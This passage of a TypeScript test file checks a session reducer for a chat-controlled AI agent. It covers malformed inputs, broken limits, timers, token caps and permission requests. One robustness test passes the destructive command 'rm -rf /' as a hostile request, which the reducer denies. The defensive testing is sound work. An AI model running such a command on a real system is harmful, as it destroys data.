      const reduced = reduce(state, untyped<SessionInput>(input), play.ctx());
      assert.equal(reduced.state, state);
      const line = only(reduced.effects, 'effect');
      assert.ok(line.type === 'log');
      assert.equal(line.level, level);
      const named = input !== null && typeof input === 'object' && 'type' in input && input !== unreadable;
      assert.deepEqual(line.fields, {
        input: named ? 'celebrate' : '(not a name)',
        stage: 'waiting_approval',
        ...(level === 'error' ? { error } : {}),
      });
    }
    const broken = { ...play.ctx(), limits: untyped<SessionLimits>(undefined) };
    for (const [stateIn, input, ctx] of [
      [undefined, reply('m-2'), play.ctx()],
      [null, reply('m-2'), play.ctx()],
      [{ ...state, record: null }, reply('m-2'), play.ctx()],
      [{ ...state, stage: 'resting' }, reply('m-2'), play.ctx()],
      [idle().state, reply('m-2'), undefined],
      [idle().state, reply('m-2'), null],
      [idle().state, reply('m-2'), broken],
    ] as const) {
      const reduced = reduce(untyped<SessionState>(stateIn), input, untyped<SessionContext>(ctx));
      assert.equal(reduced.state, stateIn);
      assert.equal(words(reduced.effects), 'log:error');
    }
  });

  it('changes nothing for an input whose fields are not what its type says, in any stage, and logs it by its type', () => {
    const malformed: [type: SessionInput['type'], input: unknown][] = [
      ['begin', { type: 'begin' }],
      ['begin', { type: 'begin', message: null }],
      ['begin', { type: 'begin', message: { id: 7, text: 'a first message' } }],
      ['begin', { type: 'begin', message: { id: '', text: 'a first message' } }],
      ['message', { type: 'message' }],
      ['message', { type: 'message', message: { id: 'm-9' } }],
      ['message', { type: 'message', message: { id: 'm-9', text: 7 } }],
      ['agent', { type: 'agent' }],
      ['agent', { type: 'agent', event: null }],
      ['agent', { type: 'agent', event: 'turn_start' }],
      ['permission', { type: 'permission', callId: 7, request: requestOf('Bash') }],
      ['permission', { type: 'permission', callId: '', request: requestOf('Bash') }],
      ['posted', { type: 'posted', slot: 'control', ref: null }],
      ['posted', { type: 'posted', slot: 'control', ref: { channel: CHANNEL } }],
      ['posted', { type: 'posted', slot: { approval: 7 }, ref: ref(CARD_TS) }],
      ['posted', { type: 'posted', slot: 'elsewhere', ref: ref(CARD_TS) }],
      ['post_failed', { type: 'post_failed', slot: null }],
      ['post_failed', { type: 'post_failed', slot: { approval: '' } }],
    ];
    for (const example of EXAMPLE_NAMES) {
      for (const [type, input] of malformed) {
        const play = EXAMPLES[example]();
        play.pass(MINUTE);
        const reduced = reduce(play.state, untyped<SessionInput>(input), play.ctx());
        const label = `${JSON.stringify(input)} in ${example}`;
        // Not even the time of the owner's last input: what is no message was not sent by the owner.
        assert.equal(reduced.state, play.state, label);
        assert.deepEqual(
          reduced.effects,
          [
            {
              type: 'log',
              level: 'warn',
              message: 'an input that is not what its type says',
              fields: { input: type, stage: play.stage },
            },
          ],
          label,
        );
      }
    }
  });

  it('logs the name of what went wrong and never its words', () => {
    const play = idle();
    const ctx: SessionContext = {
      ...play.ctx(),
      newId: () => {
        throw new RangeError('the text of the message that was being handled');
      },
    };
    const reduced = reduce(play.state, resume, ctx);
    assert.equal(reduced.state, play.state);
    assert.deepEqual(reduced.effects, [
      {
        type: 'log',
        level: 'error',
        message: 'an input could not be applied',
        fields: { input: 'resume', stage: 'idle', error: 'RangeError' },
      },
    ]);
  });

  it('answers a permission request also when it cannot be recorded: it is denied, and nothing of it is kept', () => {
    const play = running();
    const failing: [string, Partial<SessionContext>][] = [
      [
        'no id can be made',
        {
          newId: () => {
            throw new Error('out of ids');
          },
        },
      ],
      [
        'no digest can be made',
        {
          digest: () => {
            throw new Error('no digest');
          },
        },
      ],
    ];
    for (const [what, over] of failing) {
      const input = ask(requestOf('Bash'));
      const reduced = reduce(play.state, input, { ...play.ctx(), ...over });
      assert.equal(reduced.state, play.state, what);
      assert.deepEqual(
        reduced.effects,
        [
          {
            type: 'log',
            level: 'error',
            message: 'an input could not be applied',
            fields: { input: 'permission', stage: 'running', error: 'Error' },
          },
          {
            type: 'permit',
            callId: input.callId,
            decision: { allow: false, message: denyMessage({ why: 'not_shown' }) },
          },
          {
            type: 'log',
            level: 'info',
            message: 'permit',
            fields: {
              callId: input.callId,
              tool: 'Bash',
              kind: 'command',
              answer: 'deny',
              reason: 'not_shown',
            },
          },
        ],
        what,
      );
    }
  });

  it('survives a request that is nothing a request can be', () => {
    const hostile = Object.defineProperty(
      { id: 'req-x', kind: 'command', summary: 's', detail: 'd' },
      'tool',
      {
        enumerable: true,
        get: () => {
          throw new Error('unreadable');
        },
      },
    );
    for (const request of [undefined, null, 'rm -rf /', 42, [], hostile]) {
      const play = running();
      const input = {
        type: 'permission',
        callId: 'call-hostile',
        request: untyped<PermissionRequest>(request),
      } as const;
      const { state, effects } = reduce(play.state, input, play.ctx());
      // The policy of the tests cannot judge it, and so it is denied: never allowed, never asked.
      assert.equal(words(effects), 'permit:deny log:info');
      assert.equal(permitOf(effects).callId, 'call-hostile');
      assert.equal(state, play.state);
    }
    // One that the policy asks about becomes an approval like any other, and is decided like any other.
    const asked = running();
    asked.policy = () => ({ verdict: 'ask', rule: 'unclassified' });
    asked.send({ type: 'permission', callId: 'call-null', request: untyped<PermissionRequest>(null) });
    assert.equal(asked.stage, 'waiting_approval');
    assert.deepEqual(openApproval(asked).record.offers, ['approve', 'deny']);
    assert.equal(
      words(asked.send(click(approvalId(asked), 'approve'))),
      'decide:approved start:turn activity start:tick',
    );
  });

  it('sets no timer to a time that is no time: a limit that is not a number is no time at all, and one without end is the longest', () => {
    const limits: [number, number][] = [
      [Number.NaN, 0],
      [-1, 0],
      [Number.NEGATIVE_INFINITY, 0],
      [untyped<number>(undefined), 0],
      [untyped<number>('3600000'), 0],
      [Number.POSITIVE_INFINITY, Number.MAX_SAFE_INTEGER],
      [Number.MAX_VALUE, Number.MAX_SAFE_INTEGER],
      [0, 0],
      [1.5, 1.5],
    ];
    for (const [limit, ms] of limits) {
      const all: SessionLimits = {
        idleCloseMs: limit,
        approvalReminderMs: limit,
        approvalTtlMs: limit,
        turnTimeoutMs: limit,
        mentionAfterMs: limit,
        dailyTokenCap: LIMITS.dailyTokenCap,
      };
      const play = opening({ limits: all });
      const timers = (effects: SessionEffect[]): [string, number | null][] =>
        of(effects, 'timer').map((effect) => [timerKind(effect.name), effect.ms]);
      assert.deepEqual(timers(play.send(opened)), [
        ['turn', ms],
        ['tick', TICK_MS],
      ]);
      play.send(ask(requestOf('Bash')));
      assert.deepEqual(timers(play.send(posted(approvalId(play)))), [
        ['remind', ms],
        ['expire', ms],
      ]);
      const back = play.send(click(approvalId(play), 'approve'));
      assert.deepEqual(timers(back).slice(-2), [
        ['turn', ms],
        ['tick', TICK_MS],
      ]);
      assert.deepEqual(timers(play.send(completed)).at(-1), ['idle', ms]);
    }
  });

  it('goes on with a clock that tells no time: nothing is counted, and no time that is none is stored', () => {
    const play = waiting();
    const timeless = (): SessionContext => ({ ...play.ctx(), now: Number.NaN });
    let state = play.state;
    const inputs: SessionInput[] = [
      reply('m-2'),
      text('a word'),
      fire('turn'),
      fire('tick'),
      ask(requestOf('Bash')),
      { type: 'wake', awayMs: MINUTE },
      completed,
      reply('m-3'),
      stop('owner'),
      ended,
    ];
    for (const input of inputs) {
      const reduced = reduce(frozen(state), input, timeless());
      assert.equal(invariantProblem(reduced.state), undefined, input.type);
      assert.equal(badTimer(reduced.effects), undefined, input.type);
      assert.equal(errorLogged(reduced.effects), undefined, input.type);
      assert.equal(reduced.state.record.activeAt, play.state.record.activeAt, input.type);
      state = reduced.state;
    }
    assert.equal(state.stage, 'dormant');
  });

  it('counts a day whose count or cap is no number as used up', () => {
    for (const [tokensToday, dailyTokenCap] of [
      [Number.NaN, 1000],
      [0, Number.NaN],
      [untyped<number>(undefined), 1000],
      [0, untyped<number>(undefined)],
    ] as const) {
      const play = dormant({ limits: { dailyTokenCap } });
      play.tokensToday = tokensToday;
      assert.equal(words(play.send(begin())), 'say:control say:daily_cap');
      assert.equal(play.stage, 'dormant');
      // No turn starts behind a guard that cannot be read, and the message waits all the same.
      assert.deepEqual(waitingIds(play), ['m-1']);
    }
    const open = dormant({ limits: { dailyTokenCap: Number.POSITIVE_INFINITY } });
    open.tokensToday = Number.MAX_SAFE_INTEGER;
    assert.equal(
      open.send(begin()).some((effect) => effect.type === 'slot_request'),
      true,
    );
  });
});
